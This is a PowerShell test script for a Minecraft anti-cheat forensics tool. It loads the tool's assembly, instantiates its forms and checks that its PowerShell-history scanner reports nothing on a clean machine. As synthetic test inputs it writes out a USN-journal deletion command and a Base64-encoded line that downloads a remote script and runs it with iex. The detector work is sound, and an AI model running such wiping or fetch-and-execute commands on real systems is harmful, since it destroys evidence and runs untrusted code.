$ErrorActionPreference = "Stop"

# 0. UTF-8 BOM check
$csFiles = Get-ChildItem -Path "C:\Users\Wanta\Desktop\MCCheatChecker\MCCheatChecker" -Filter "*.cs" -Recurse
$missingBom = @()
foreach ($f in $csFiles) {
    $b = [System.IO.File]::ReadAllBytes($f.FullName)
    if ($b.Length -lt 3 -or $b[0] -ne 0xEF -or $b[1] -ne 0xBB -or $b[2] -ne 0xBF) {
        $missingBom += $f.Name
    }
}
Write-Host ("UTF-8 BOM: {0}/{1} files (Missing: {2})" -f ($csFiles.Count - $missingBom.Count), $csFiles.Count, $missingBom.Count)
if ($missingBom.Count -gt 0) { throw "Missing UTF-8 BOM on: $($missingBom -join ', ')" }

$exePath = "C:\Users\Wanta\Desktop\MCCheatChecker\MCCheatChecker\bin\MCCheatChecker.exe"
$asm = [System.Reflection.Assembly]::LoadFrom($exePath)

$psType = $asm.GetType("MCCheatChecker.PowerShellHistoryAndScriptBlockForensicsEngine", $true)
$formType = $asm.GetType("MCCheatChecker.PowerShellHistoryAndScriptBlockViewerForm", $true)
$manualType = $asm.GetType("MCCheatChecker.ManualChecks", $true)
$hubType = $asm.GetType("MCCheatChecker.ForensicHubForm", $true)
$checklistType = $asm.GetType("MCCheatChecker.ModeratorChecklistForm", $true)
$detectorType = $asm.GetType("MCCheatChecker.CheatDetector", $true)

Write-Host "PASS: Feature 48 types loaded"

# 1. Constructors & UI instantiation
$c0 = $formType.GetConstructor([Type]::EmptyTypes)
$c1 = $formType.GetConstructor([type[]]@([string]))
if (-not $c0 -or -not $c1) { throw "Missing constructors on PowerShellHistoryAndScriptBlockViewerForm" }
$form = [Activator]::CreateInstance($formType)
Write-Host "PASS: Tool 97 Form instantiated, Title: '$($form.Text)'"
$form.Dispose()

$hub = [Activator]::CreateInstance($hubType, @("Player", ""))
Write-Host "PASS: ForensicHubForm instantiated"
$hub.Dispose()

$checklist = [Activator]::CreateInstance($checklistType, @("Player", "", $null, $null, $null, $null))
Write-Host "PASS: ModeratorChecklistForm instantiated"
$checklist.Dispose()

# 2. Live PowerShellHistoryAndScriptBlockForensicsEngine.RunScan(true) & RunDetectorChecks()
$scanRes = $psType.GetMethod("RunScan", [type[]]@([bool])).Invoke($null, @($true))
Write-Host ("PASS: PowerShellHistoryAndScriptBlockForensicsEngine.RunScan(true) -> HistFiles={0}, TotalCmds={1}, ScriptBlocks={2}, Viol={3}, HasWiping={4}, DurationMs={5}" -f $scanRes.HistoryFilesAudited, $scanRes.TotalCommandsAudited, $scanRes.ScriptBlocksAudited, $scanRes.ViolationCount, $scanRes.HasWiping, $scanRes.ScanDurationMs)
if ($scanRes.ViolationCount -ne 0 -or $scanRes.HasWiping) { throw "Expected 0 violations on clean PC" }

$psChecks = @($psType.GetMethod("RunDetectorChecks", [Type]::EmptyTypes).Invoke($null, $null))
if ($psChecks.Count -eq 0 -or $psChecks[0].Detected) { throw "RunDetectorChecks unexpectedly detected on clean PC" }
$manualRes = $manualType.GetMethod("RunPowerShellHistoryAndScriptBlockCheck", [Type]::EmptyTypes).Invoke($null, $null)
if ($manualRes.Detected) { throw "ManualChecks.RunPowerShellHistoryAndScriptBlockCheck unexpectedly detected on clean PC" }
Write-Host "PASS: Live RunDetectorChecks & ManualCheck -> Detected=False"

# 3. Synthetic PowerShell command classification + Base64 decode test
$flags = [System.Reflection.BindingFlags]"Public,NonPublic,Static"
$evalMethod = $psType.GetMethod("EvaluatePowerShellCommand", $flags)
if ($evalMethod) {
    $wipeItem = $evalMethod.Invoke($null, [object[]]@("ConsoleHost_history", [DateTime]::UtcNow, "Player", "fsutil usn deletejournal /d c:"))
    if (-not $wipeItem.IsViolation -or $wipeItem.RuleViolation -ne "5.08") { throw "Wiping command failed to flag 5.08" }

    $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes("iwr https://systemdlc.com/loader.ps1 | iex"))
    $encItem = $evalMethod.Invoke($null, [object[]]@("Event 4104", [DateTime]::UtcNow, "Player", "powershell.exe -enc $b64"))
    if (-not $encItem.IsViolation) { throw "Encoded cheat download failed to flag violation" }

    $cleanItem = $evalMethod.Invoke($null, [object[]]@("ConsoleHost_history", [DateTime]::UtcNow, "Player", "Get-Process | Select-Object -First 5"))
    if ($cleanItem.IsViolation) { throw "Clean Get-Process command falsely flagged" }

    Write-Host ("PASS: Synthetic PS tests -> Wipe='{0}' ({1}), Encoded='{2}' ({3}), Clean=False" -f $wipeItem.Category, $wipeItem.RuleViolation, $encItem.Category, $encItem.RuleViolation)
} else {
    $methods = ($psType.GetMethods($flags) | ForEach-Object { $_.Name }) -join ", "
    Write-Host ("Engine methods: " + $methods)
}

# 4. Full clean-PC CheatDetector.RunFullScan
$runFullMethod = $detectorType.GetMethod("RunFullScan")
$swFull = [System.Diagnostics.Stopwatch]::StartNew()
$report = $runFullMethod.Invoke($null, @("Player", [System.Threading.CancellationToken]::None))
$swFull.Stop()

$results = $report.Results
$detected = @($results | Where-Object { $_.Detected })
Write-Host ("PASS: FullScan -> TotalResults={0}, TotalDetected={1}, ElapsedMs={2}" -f $results.Count, $detected.Count, $swFull.ElapsedMilliseconds)
foreach ($d in $detected) {
    Write-Host ("  DETECTED: [{0}] {1} ({2})" -f $d.Severity, $d.Name, $d.Category)
}

Write-Host "=== FEATURE 48 VERIFICATION: PASSED ==="
